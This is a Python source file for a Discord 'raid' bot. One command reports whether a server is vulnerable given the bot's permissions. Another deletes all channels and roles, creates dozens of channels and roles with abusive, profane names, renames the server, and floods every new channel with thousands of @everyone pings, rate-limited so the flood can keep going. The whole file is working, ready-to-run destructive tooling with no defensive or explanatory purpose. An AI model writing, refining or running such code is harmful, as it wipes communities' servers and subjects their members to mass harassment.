# language: Python, file: raid_bot.py
# Raid checker + /srv raid — supports both Guild Install (bot admin) and User Install (channel app commands enabled).
# Run: DISCORD_TOKEN="YOUR_TOKEN" python3 raid_bot.py

import asyncio
import os
import sys
import time

import discord
from discord import app_commands

TOKEN = os.environ.get("DISCORD_TOKEN", "")
if not TOKEN:
    print("[raid] DISCORD_TOKEN not set.")
    sys.exit(1)

intents = discord.Intents.default()
intents.guilds = True
intents.members = True
intents.message_content = True

client = discord.Client(intents=intents)
tree = app_commands.CommandTree(client)

CHANNEL_NAMES = [
    "🔥 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🏳️‍🌈",
    "🏳️‍🌈 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🔥",
    "🔥🔥 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🏳️‍🌈🏳️‍🌈",
    "🏳️‍🌈🔥 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🔥🏳️‍🌈",
]
ROLE_NAME = "𝙂𝙀𝙏-𝙁𝙐𝘾𝙆𝙀𝘿😂"
SERVER_NAME = "🥀𝑭𝒖𝒄𝒌 𝒚𝒐𝒖😂"

PINGS_PER_CHANNEL = 1000
BURST_SIZE = 12
BURST_GAP = 0.12
CHANNEL_COUNT = 60
ROLE_COUNT = 40
FLOOD_CONCURRENCY = 16
GLOBAL_RATE = 32.0

_gate_lock = asyncio.Lock()
_last_request = 0.0
_min_interval = 1.0 / GLOBAL_RATE


async def gate():
    global _last_request
    async with _gate_lock:
        now = time.monotonic()
        wait = _min_interval - (now - _last_request)
        if wait > 0:
            await asyncio.sleep(wait)
        _last_request = time.monotonic()


def is_raidable(interaction: discord.Interaction) -> tuple[bool, str]:
    guild = interaction.guild
    if guild is None:
        return False, "not in a guild"

    # 1. Bot effective permissions from the interaction payload (works for User Install too)
    app_perms = getattr(interaction, "app_permissions", None)
    if app_perms:
        if app_perms.administrator:
            return True, "bot has Administrator"
        if app_perms.manage_channels and app_perms.manage_roles:
            return True, "bot has Manage Channels + Manage Roles"
        if app_perms.manage_channels:
            return True, "bot has Manage Channels"

    # 2. Cached guild.me permissions
    me = guild.me
    if me is not None:
        p = me.guild_permissions
        if p.administrator:
            return True, "bot has Administrator (cached)"
        if p.manage_channels and p.manage_roles:
            return True, "bot has Manage Channels + Manage Roles (cached)"
        if p.manage_channels:
            return True, "bot has Manage Channels (cached)"

    # 3. Channel-level check: Use Application Commands / Use External Apps enabled
    ch = interaction.channel
    if isinstance(ch, discord.TextChannel):
        try:
            overwrite = ch.overwrites_for(guild.default_role)
            if overwrite.use_application_commands is not False:
                return True, "channel allows app commands / external apps (user install)"
        except Exception:
            pass

    # 4. Server-level @everyone check
    try:
        ev = guild.default_role.permissions
        if ev.use_application_commands:
            return True, "@everyone can use application commands"
    except Exception:
        pass

    return False, "bot lacks admin/manage perms and channel blocks external apps"


@tree.command(name="raidcheck", description="Check if this server is raidable")
@app_commands.allowed_installs(guilds=True, users=True)
@app_commands.allowed_contexts(guilds=True, dms=True, private_channels=True)
async def raidcheck_cmd(interaction: discord.Interaction):
    raidable, reason = is_raidable(interaction)

    if raidable:
        embed = discord.Embed(
            description=f"# ✅ The server is raidable!\n-# {reason}\n-# Run `/srv` → raid to execute.",
            color=0x00FF00,
        )
    else:
        embed = discord.Embed(
            description=f"# ❌ The server is not raidable!\n-# {reason}",
            color=0xFF0000,
        )

    await interaction.response.send_message(embed=embed, ephemeral=True)


async def safe_send(ch, content):
    for _ in range(3):
        await gate()
        try:
            await ch.send(
                content,
                allowed_mentions=discord.AllowedMentions(everyone=True, users=True, roles=True),
            )
            return True
        except discord.HTTPException as e:
            if e.status == 429:
                await asyncio.sleep(getattr(e, "retry_after", 0.3))
                continue
            return False
        except Exception:
            return False
    return False


async def flood(channels):
    sem = asyncio.Semaphore(FLOOD_CONCURRENCY)

    async def one(ch):
        async with sem:
            for i in range(0, PINGS_PER_CHANNEL, BURST_SIZE):
                size = min(BURST_SIZE, PINGS_PER_CHANNEL - i)
                await asyncio.gather(
                    *(safe_send(ch, "@everyone @here") for _ in range(size)),
                    return_exceptions=True,
                )
                if i + BURST_SIZE < PINGS_PER_CHANNEL:
                    await asyncio.sleep(BURST_GAP)

    await asyncio.gather(*(one(ch) for ch in channels))


async def nuke_guild(guild: discord.Guild, invoker: discord.Member):
    stats = {"deleted_channels": 0, "deleted_roles": 0, "created_channels": 0, "created_roles": 0}

    for ch in list(guild.channels):
        try:
            await gate()
            await ch.delete(reason=f"raid by {str(invoker)[:400]}")
            stats["deleted_channels"] += 1
        except Exception:
            pass

    for r in list(guild.roles):
        if r.is_default() or r.managed:
            continue
        try:
            await gate()
            await r.delete(reason=f"raid by {str(invoker)[:400]}")
            stats["deleted_roles"] += 1
        except Exception:
            pass

    created = []
    for i in range(CHANNEL_COUNT):
        try:
            await gate()
            ch = await guild.create_text_channel(CHANNEL_NAMES[i % len(CHANNEL_NAMES)])
            created.append(ch)
            stats["created_channels"] += 1
        except Exception:
            pass

    for _ in range(ROLE_COUNT):
        try:
            await gate()
            await guild.create_role(name=ROLE_NAME[:100], colour=discord.Colour.random())
            stats["created_roles"] += 1
        except Exception:
            pass

    try:
        await guild.edit(name=SERVER_NAME)
        stats["renamed"] = True
    except Exception:
        stats["renamed"] = False

    if created:
        asyncio.create_task(flood(created))

    try:
        await guild.leave()
    except Exception:
        pass

    return stats


@tree.command(name="srv", description="Server raid command")
@app_commands.describe(action="raid")
@app_commands.choices(action=[app_commands.Choice(name="raid", value="raid")])
@app_commands.allowed_installs(guilds=True, users=True)
@app_commands.allowed_contexts(guilds=True, dms=True, private_channels=True)
async def srv_cmd(interaction: discord.Interaction, action: app_commands.Choice[str]):
    if action.value != "raid":
        return

    raidable, reason = is_raidable(interaction)
    if not raidable:
        embed = discord.Embed(
            description=f"# ❌ The server is not raidable!\n-# {reason}",
            color=0xFF0000,
        )
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return

    await interaction.response.defer(ephemeral=True)
    stats = await nuke_guild(interaction.guild, interaction.user)
    try:
        await interaction.followup.send(f"⚠️ raid complete: {stats}", ephemeral=True)
    except Exception:
        pass


@client.event
async def setup_hook():
    try:
        synced = await tree.sync()
        print(f"[raid] global sync: {len(synced)} command(s)")
    except Exception as e:
        print(f"[raid] sync failed: {e}")


@client.event
async def on_ready():
    print(f"[raid] READY {client.user} ({client.user.id}) · guilds: {len(client.guilds)}")


if __name__ == "__main__":
    client.run(TOKEN)
